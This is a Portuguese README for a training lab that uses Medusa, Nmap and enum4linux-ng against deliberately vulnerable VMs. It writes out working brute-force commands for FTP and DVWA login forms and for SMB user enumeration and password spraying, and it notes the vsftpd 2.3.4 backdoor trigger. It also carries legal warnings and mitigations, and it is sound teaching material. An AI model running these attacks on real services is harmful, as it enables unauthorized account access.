# Laboratório de Força Bruta — FTP, DVWA e SMB (Kali Linux + Medusa)

Projeto prático para o desafio da DIO *"Implementar, documentar e compartilhar um projeto prático
utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis, para simular
cenários de ataque de força bruta e exercitar medidas de prevenção."*

Em vez de rodar os comandos soltos no Kali e depois reunir prints manualmente, este projeto empacota
a metodologia inteira (ferramentas, captura de evidência com hash e gerador de relatório em PDF) em
um contêiner Docker, para que qualquer pessoa — inclusive quem for avaliar este projeto — consiga
reproduzir exatamente os mesmos passos.

> **Autor:** Márcio Almeida de Souza
> **Escopo:** laboratório pessoal, isolado, sem alvos de terceiros.

---

## Sumário

1. [Aviso legal e ético](#1-aviso-legal-e-ético)
2. [Visão geral da arquitetura](#2-visão-geral-da-arquitetura)
3. [Pré-requisitos](#3-pré-requisitos)
4. [Montagem do ambiente vulnerável (VirtualBox)](#4-montagem-do-ambiente-vulnerável-virtualbox)
5. [Construção e uso do contêiner](#5-construção-e-uso-do-contêiner)
6. [Cenário 1 — Força bruta em FTP (Metasploitable2)](#6-cenário-1--força-bruta-em-ftp-metasploitable2)
7. [Cenário 2 — Automação de tentativas no formulário do DVWA](#7-cenário-2--automação-de-tentativas-no-formulário-do-dvwa)
8. [Cenário 3 — Enumeração de usuários e password spraying em SMB](#8-cenário-3--enumeração-de-usuários-e-password-spraying-em-smb)
9. [Geração do relatório em PDF](#9-geração-do-relatório-em-pdf)
10. [Encerramento, hashes e descarte](#10-encerramento-hashes-e-descarte)
11. [Lições aprendidas e limitações](#11-lições-aprendidas-e-limitações)
12. [Recomendações de mitigação (resumo)](#12-recomendações-de-mitigação-resumo)
13. [Estrutura de arquivos do projeto](#13-estrutura-de-arquivos-do-projeto)
14. [O que foi efetivamente testado antes da entrega](#14-o-que-foi-efetivamente-testado-antes-da-entrega)

---

## 1. Aviso legal e ético

Este projeto só é legítimo porque **todos os alvos são máquinas virtuais de minha propriedade,
intencionalmente vulneráveis, rodando em uma rede host-only isolada, sem rota para a internet**:

- **Metasploitable2**: distribuição da Rapid7 criada de propósito para ser invadida em laboratório.
  Suas credenciais e vulnerabilidades são públicas e documentadas pelo próprio fabricante.
- **DVWA (Damn Vulnerable Web Application)**: aplicação web criada de propósito para treino de
  segurança ofensiva, com níveis de segurança configuráveis (Low/Medium/High/Impossible).

**Nunca repita os comandos deste README contra um IP, domínio, Wi-Fi ou serviço que não seja seu ou
para o qual você não tenha autorização expressa e por escrito.** No Brasil, acessar dispositivo
informático alheio sem autorização, mediante violação de mecanismo de segurança, é crime (art. 154-A
do Código Penal — Lei nº 12.737/2012, "Lei Carolina Dieckmann"). Fora do laboratório, isso também
pode violar a Lei Geral de Proteção de Dados (Lei nº 13.709/2018) quando há dados pessoais de
terceiros envolvidos, e o Marco Civil da Internet (Lei nº 12.965/2014).

As wordlists incluídas (`wordlists/usuarios.txt`, `wordlists/senhas.txt`) são pequenas, de uso
didático, e reúnem apenas as credenciais que o próprio projeto Metasploitable2 documenta publicamente
como contas de teste, mais senhas genéricas de listas públicas de auditoria. Não as use fora deste
laboratório.

## 2. Visão geral da arquitetura

```
┌──────────────────────────────┐        rede host-only         ┌──────────────────────────────┐
│   Host (seu computador)      │      VirtualBox (ex.: vboxnet0) │        VM "alvo"              │
│                               │ ───────────────────────────────▶│                               │
│  ┌─────────────────────────┐ │        192.168.56.0/24          │   Metasploitable2             │
│  │ Contêiner "atacante"    │ │                                  │   - FTP (vsftpd 2.3.4)        │
│  │ (este projeto)          │ │◀─────────────────────────────────│   - SMB (Samba)               │
│  │ IP: 192.168.56.101      │ │                                  │   - DVWA (via Apache/PHP)      │
│  │ Medusa, Nmap,           │ │                                  │   IP: 192.168.56.102           │
│  │ enum4linux-ng,          │ │                                  │                               │
│  │ smbclient, curl         │ │                                  └──────────────────────────────┘
│  └─────────────────────────┘ │
└──────────────────────────────┘
```

O contêiner **substitui o Kali apenas como "caixa de ferramentas do atacante"**: ele roda com
`--network host`, então enxerga a rede host-only do VirtualBox como se fosse o próprio host. Os
alvos (Metasploitable2 e DVWA) continuam sendo VMs separadas — eles **não** entram na imagem Docker,
porque o objetivo é auditar serviços de rede, não simular tudo dentro de um único processo.

Por que um contêiner, e não só uma lista de comandos?

- **Reprodutibilidade**: quem for avaliar este projeto roda `docker build` e tem exatamente as
  mesmas versões de ferramentas que eu usei, sem precisar instalar nada no próprio Kali.
- **Evidência com cadeia de custódia**: o utilitário `cap` (incluído na imagem) executa cada comando,
  grava a saída como imagem PNG com cabeçalho (caso, data/hora, comando, código de saída) e também
  grava o texto bruto com o hash SHA-256 da saída. Isso substitui o "print de tela" manual e deixa
  claro que a evidência não foi editada depois.
- **Relatório consistente**: o mesmo gerador de PDF (`gerar_relatorio.py`) lê as evidências e monta o
  relatório final, com seções de metodologia, achados, recomendações e anexos — sempre na mesma
  estrutura, documento após documento.

## 3. Pré-requisitos

- **VirtualBox** instalado no host (Windows, Linux ou macOS).
- **Docker** instalado em uma máquina Linux (pode ser o próprio Kali, uma VM Linux à parte, ou o
  host se já for Linux). O contêiner usa `--network host` para alcançar a rede host-only do
  VirtualBox, e isso só funciona em Linux — é uma limitação do Docker, não deste projeto.
- Imagens das VMs:
  - **Metasploitable2**: baixe em <https://docs.rapid7.com/metasploit/metasploitable-2/> (imagem
    oficial da Rapid7, pronta para importar no VirtualBox).
  - **DVWA**: pode rodar dentro do próprio Metasploitable2 (se a versão usada já incluir XAMPP/Apache
    com PHP) ou em uma VM/contêiner separado. A forma mais simples para quem está começando é a
    imagem Docker oficial `vulnerables/web-dvwa` — mas, se preferir seguir o espírito 100% VirtualBox
    do desafio, instale-a manualmente em uma VM Debian/Ubuntu mínima com Apache + PHP + MySQL.

## 4. Montagem do ambiente vulnerável (VirtualBox)

1. **Criar a rede host-only**
   `Arquivo → Configurações de Rede do Host` (ou `Gerenciador de Rede Host-Only`) → criar uma rede,
   por exemplo `vboxnet0`, com o adaptador IPv4 `192.168.56.1/24` e o DHCP **desligado** (prefira IPs
   fixos, para os comandos deste README funcionarem sem alteração).

2. **Importar e configurar o Metasploitable2**
   - Importe o `.vmdk`/`.ova` da Metasploitable2.
   - Em `Configurações → Rede`, defina o Adaptador 1 como **Rede Exclusiva do Hospedeiro (host-only)**,
     apontando para a rede criada no passo anterior.
   - Ligue a VM. O usuário/senha padrão de login no console é `msfadmin` / `msfadmin` (documentado
     pelo próprio fabricante).
   - Dentro da VM, confirme o IP: `ip a` ou `ifconfig`. Se não vier fixo, configure um IP estático na
     faixa `192.168.56.0/24` (ex.: `192.168.56.102`) editando `/etc/network/interfaces`.

3. **Confirmar os serviços vulneráveis já ativos**
   O Metasploitable2 já vem com FTP (vsftpd 2.3.4) e Samba rodando por padrão. Confirme com
   `nmap` a partir do contêiner (seção 5) depois que a rede estiver de pé.

4. **DVWA**
   - Se estiver usando a opção embutida no Metasploitable2, acesse
     `http://192.168.56.102/dvwa/` pelo navegador do host (que também deve estar na mesma rede
     host-only, ou acessível via NAT do VirtualBox em outro adaptador).
   - Login padrão do DVWA: `admin` / `password`.
   - Em `DVWA Security`, selecione o nível **Low** para o módulo *Brute Force*. Esse nível não usa
     token CSRF nem bloqueio de conta — é o cenário pensado para este tipo de exercício. Documente
     esse nível no relatório: ele é a causa raiz da vulnerabilidade, não só uma opção de teste.

5. **Rede isolada de verdade**
   Para reforçar que não há rota para a internet durante os testes, use **apenas** o adaptador
   host-only nas VMs alvo (sem NAT, sem bridge). Deixe o NAT só na VM/host que vai acessar a internet
   para baixar pacotes, e desligue-o durante o ataque, se quiser ser rigoroso.

## 5. Construção e uso do contêiner

```bash
git clone <seu-repositório>              # ou extraia o .tar.gz deste projeto
cd bruteforce-lab-toolbox
docker build -t bruteforce-lab:1 .
docker run --rm bruteforce-lab:1 lab-check     # confere ferramentas e versões instaladas
```

Abrir uma sessão de laboratório (a pasta do host vira `/case` dentro do contêiner):

```bash
./run.sh ~/lab/LAB-BRUTEFORCE-001
```

Dentro do contêiner:

```bash
lab-init                 # cria evidencias/ brutos/ logs/ relatorio/ e caso.env
cp -r /opt/lab/wordlists .   # traz as wordlists de exemplo para a pasta do caso (opcional editar)
nano caso.env             # confirme os IPs do Kali e do alvo
source caso.env
```

O comando central é o **`cap`**: ele roda o comando informado, mostra a saída normalmente no
terminal e, além disso, grava `evidencias/achado_NN.png` (a "captura de tela", renderizada a partir
do texto real do terminal, com cabeçalho de caso/data/hora e rodapé com código de saída e hash
SHA-256 da saída) e `logs/cmd_NN.txt` (o texto completo, para quando a imagem corta uma saída muito
longa). A numeração é sequencial e automática.

```bash
cap nmap -Pn -sV -p 21,80,139,445 "$IP_METASPLOITABLE"
```

> Pipes e redirecionamentos precisam ir **entre aspas simples**, porque `cap` executa o argumento
> inteiro em um shell:
> `cap 'curl -s http://192.168.56.102/dvwa/login.php | grep user_token'`

## 6. Cenário 1 — Força bruta em FTP (Metasploitable2)

**Objetivo:** validar se o serviço FTP aceita credenciais fracas e documentar o resultado, mesmo
quando ele é negativo.

```bash
# 1) Confirmar o serviço e a versão exposta
cap nmap -Pn -sV -p21 "$IP_METASPLOITABLE"

# 2) Força bruta com Medusa (módulo ftp), usuário fixo e wordlist de senhas
cap medusa -h "$IP_METASPLOITABLE" -u msfadmin -P wordlists/senhas.txt -M ftp -t 4 -f

# 3) Alternativa: usuário e senha, ambos por wordlist (spraying clássico)
cap medusa -h "$IP_METASPLOITABLE" -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f
```

Flags usadas: `-h` host; `-u`/`-U` usuário fixo ou wordlist; `-P` wordlist de senhas; `-M ftp` módulo
FTP; `-t 4` paralelismo (4 threads — mantenha baixo em laboratório para não derrubar o serviço);
`-f` para na primeira credencial válida encontrada por usuário.

```bash
# 4) Validar manualmente a credencial encontrada (segunda fonte, não é só confiar no Medusa)
cap ftp "$IP_METASPLOITABLE"
# dentro do prompt da ftp: usuário e senha encontrados; "ls" para confirmar o acesso; "bye" para sair
```

**Achado esperado:** o vsftpd 2.3.4 do Metasploitable2 é a mesma versão que carrega a *backdoor*
pública **CVE-2011-2523** (um `:)` no campo de usuário abre um shell na porta 6200). Vale a pena
documentar essa versão como achado **Crítico** mesmo que o foco do exercício seja só a força bruta —
é exatamente o tipo de informação que o `nmap -sV` já revela de graça, antes de qualquer tentativa de
senha.

## 7. Cenário 2 — Automação de tentativas no formulário do DVWA

**Objetivo:** automatizar tentativas de login no formulário web e entender por que isso funciona (ou
não) dependendo da proteção da aplicação.

```bash
# 1) Inspecionar o formulário antes de atacar: existe token CSRF (user_token)?
cap 'curl -s -c cookie.txt "$URL_DVWA" | grep -i user_token'
```

No nível de segurança **Low** do DVWA, o módulo *Brute Force* **não** usa token CSRF nem bloqueio de
conta — por isso o ataque abaixo funciona de primeira. Nos níveis Medium/High/Impossible, a própria
DVWA passa a exigir um token novo a cada requisição, o que **invalida um replay simples de
formulário** (Medusa/Hydra "clássicos" não resolvem isso sozinhos; seria necessário um script que
busca um token novo antes de cada tentativa). Documentar essa diferença é, por si só, um achado de
metodologia tão importante quanto a senha encontrada.

```bash
# 2) Força bruta no formulário (nível Low), módulo http de formulário do Medusa
cap medusa -h "$IP_DVWA" -u admin -P wordlists/senhas.txt -M http \
  -m FORM:"/dvwa/vulnerabilities/brute/?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect" -t 4
```

Ajuste o caminho (`/dvwa/vulnerabilities/brute/`) conforme a instalação, e inclua o(s) cookie(s) de
sessão/segurança da DVWA se o seu módulo HTTP do Medusa exigir (`-m COOKIE-STRING:"..."`); copie-os
da etapa 1.

```bash
# 3) Validar manualmente: logar pelo navegador com a credencial encontrada
# (print do navegador logado pode ser salvo em evidencias/achado_NN.png manualmente, se preferir)
```

## 8. Cenário 3 — Enumeração de usuários e password spraying em SMB

**Objetivo:** primeiro enumerar quem existe no serviço (sem autenticação, se possível), depois testar
poucas senhas contra muitos usuários (password spraying) — o inverso do FTP, e a técnica que evita
bloqueio de conta em ambientes reais com política de lockout.

```bash
# 1) Descobrir o serviço e testar sessão nula/anônima
cap nmap -Pn -sV -p139,445 "$IP_METASPLOITABLE"
cap smbclient -L "//$IP_METASPLOITABLE/" -N

# 2) Enumerar usuários (RID cycling / sessão nula)
cap enum4linux-ng -A "$IP_METASPLOITABLE"
```

Redirecione a enumeração de usuários para `brutos/enum4linux_smb.txt` (ex.:
`enum4linux-ng -A "$IP_METASPLOITABLE" | tee brutos/enum4linux_smb.txt`) além de capturar com `cap`,
para que o gerador de relatório também conte os usuários automaticamente no Anexo C.

```bash
# 3) Password spraying: poucas senhas, muitos usuários, módulo smbnt do Medusa
cap medusa -h "$IP_METASPLOITABLE" -U wordlists/usuarios.txt -P wordlists/senhas.txt -M smbnt -t 2 -f
```

Use `-t 2` (poucas threads) de propósito: em um ambiente real com política de bloqueio de conta, um
spray agressivo faz mais mal do que bem (derruba contas de usuários legítimos). Documentar essa
escolha é parte da "boa prática" que o desafio pede.

```bash
# 4) Validar manualmente o acesso encontrado
cap smbclient "//$IP_METASPLOITABLE/tmp" -U "usuario%senha"
```

## 9. Geração do relatório em PDF

```bash
relatorio --init      # cria achados.json (pule se já tiver gerado evidências com `cap`)
relatorio --auto      # lê evidencias/ e brutos/, pré-preenche título/risco/data a partir do OCR
nano achados.json      # revise: descrição, fonte_2 (segunda confirmação), risco e recomendação
relatorio              # gera relatorio/relatorio_final.pdf
```

O `--auto` sugere o nível de risco a partir de palavras-chave na própria evidência (ex.:
`ACCOUNT FOUND` do Medusa vira Alto/Crítico, enumeração de usuários via `Account:` vira Médio,
`vsftpd 2.3.4` vira Crítico por causa da *backdoor* conhecida). **Essa sugestão é só um ponto de
partida — revise cada achado manualmente antes de considerar o relatório pronto.**

O gerador fica fixo na imagem (`/opt/lab/gerar_relatorio.py`), não na pasta do caso, para não correr o
risco de ser sobrescrito por engano.

## 10. Encerramento, hashes e descarte

```bash
exiftool evidencias/*.png > logs/exif.txt
find brutos evidencias -type f -print0 | sort -z | xargs -0 sha256sum > logs/hashes_sha256.txt
exiftool -all= relatorio/relatorio_final.pdf && rm -f relatorio/*_original
qpdf --linearize relatorio/relatorio_final.pdf relatorio/relatorio_final_limpo.pdf
```

Depois da entrega/avaliação, reverta as VMs para um snapshot limpo (ou destrua-as) e descarte as
wordlists e credenciais específicas do laboratório — elas não têm valor fora dele.

## 11. Lições aprendidas e limitações

- **Resultado incompleto não é resultado negativo.** Se o Medusa não encontrou nada com a wordlist
  pequena deste projeto, isso não prova que o serviço é seguro — prova só que essas credenciais
  específicas não funcionaram. Documente a wordlist usada junto com o resultado.
- **DVWA com CSRF (Medium+) derrota um replay simples de formulário.** Isso não é uma falha da
  ferramenta: é a mitigação funcionando. Vale testar nos dois níveis (Low e Medium) só para mostrar a
  diferença no relatório.
- **Password spraying existe por causa do bloqueio de conta.** Testar muitas senhas contra um único
  usuário (FTP) é diferente de testar poucas senhas contra muitos usuários (SMB) — a segunda técnica
  é a que, na prática, passa despercebida por políticas de lockout mal configuradas.
- **A versão de um serviço já é um achado**, antes mesmo de qualquer senha ser testada: o `nmap -sV`
  revelando `vsftpd 2.3.4` já aponta para uma vulnerabilidade pública conhecida.
- **`--network host` só funciona com Docker em Linux.** Em Docker Desktop (Windows/macOS) o contêiner
  não enxerga a rede host-only do VirtualBox da mesma forma; rode o Docker dentro de uma VM Linux ou
  no próprio Kali.

## 12. Recomendações de mitigação (resumo)

| Serviço | Mitigação principal |
|---|---|
| FTP | Desativar login anônimo, atualizar a versão, bloqueio de conta (fail2ban), preferir SFTP/FTPS |
| DVWA / web | Bloqueio de conta, CAPTCHA, token CSRF por requisição, rate limiting, MFA |
| SMB | Desativar sessão nula, desativar SMBv1, habilitar SMB signing, segmentar a rede |
| Geral | Monitorar tentativas de autenticação, MFA sempre que possível, repetir o teste após corrigir |

A lista completa, com a justificativa de cada item, está na seção 10 do PDF gerado
(`gerar_relatorio.py`).

## 13. Estrutura de arquivos do projeto

```
bruteforce-lab-toolbox/
├── Dockerfile                 # imagem com Medusa, Nmap, enum4linux-ng, smbclient, exiftool, qpdf, 7z...
├── run.sh                     # ./run.sh <pasta-do-caso> [comando]
├── caso.env.example           # IPs do laboratório e caminhos das wordlists
├── gerar_relatorio.py         # gerador do relatório em PDF (fixo na imagem em /opt/lab)
├── wordlists/
│   ├── usuarios.txt           # contas de teste documentadas pelo Metasploitable2 + genéricas
│   └── senhas.txt             # senhas fracas de listas públicas de auditoria
├── scripts/
│   ├── cap                    # executa um comando e grava evidência (PNG + log) numerada
│   ├── render_png.py          # renderiza a saída do terminal como imagem (cabeçalho/rodapé/hash)
│   ├── entry.sh               # ponto de entrada do contêiner
│   ├── lab-init / lab-check / lab-help
├── etc/bashrc                 # ambiente interativo do contêiner
└── README.md                  # este arquivo
```

## 14. O que foi efetivamente testado antes da entrega

Para ser transparente com quem for avaliar este projeto:

- **Testado fora do Docker** (Python 3.13, mesmo ambiente de desenvolvimento): o script `cap`, o
  renderizador `render_png.py` (cores ANSI, mascaramento de segredos, corte de saída longa, código de
  saída, hash SHA-256) e o fluxo completo `cap` → `achados.json --auto` → `relatorio` → PDF, com
  saídas de Medusa/Nmap/enum4linux **simuladas** (texto de exemplo, não um ataque real). O PDF de 14
  páginas gerado nesse teste confirma que a lógica de classificação de risco (`ACCOUNT FOUND` → Alto,
  `vsftpd 2.3.4` → Crítico, enumeração de usuários → Médio) funciona corretamente.
- **Não testado neste ambiente**: o `docker build` em si (o ambiente de geração deste projeto não tem
  um daemon Docker acessível, nem acesso irrestrito aos repositórios `apt` do Debian) e a execução
  real do Medusa/Nmap/enum4linux-ng contra um Metasploitable2/DVWA de verdade. **Antes de usar em
  laboratório, rode `docker build -t bruteforce-lab:1 .` e `docker run --rm bruteforce-lab:1
  lab-check`** para confirmar que todas as ferramentas instalaram corretamente; se algum pacote
  `apt` tiver mudado de nome entre versões do Debian, ajuste o `Dockerfile` e, se quiser, me avise com
  o erro para eu corrigir.
- As versões das ferramentas não estão fixadas (`apt`/`pip` pegam a versão mais recente disponível no
  momento do build). Guarde a saída de `lab-check` junto com cada execução do laboratório, para que o
  relatório seja reprodutível mesmo que uma ferramenta mude de comportamento no futuro.
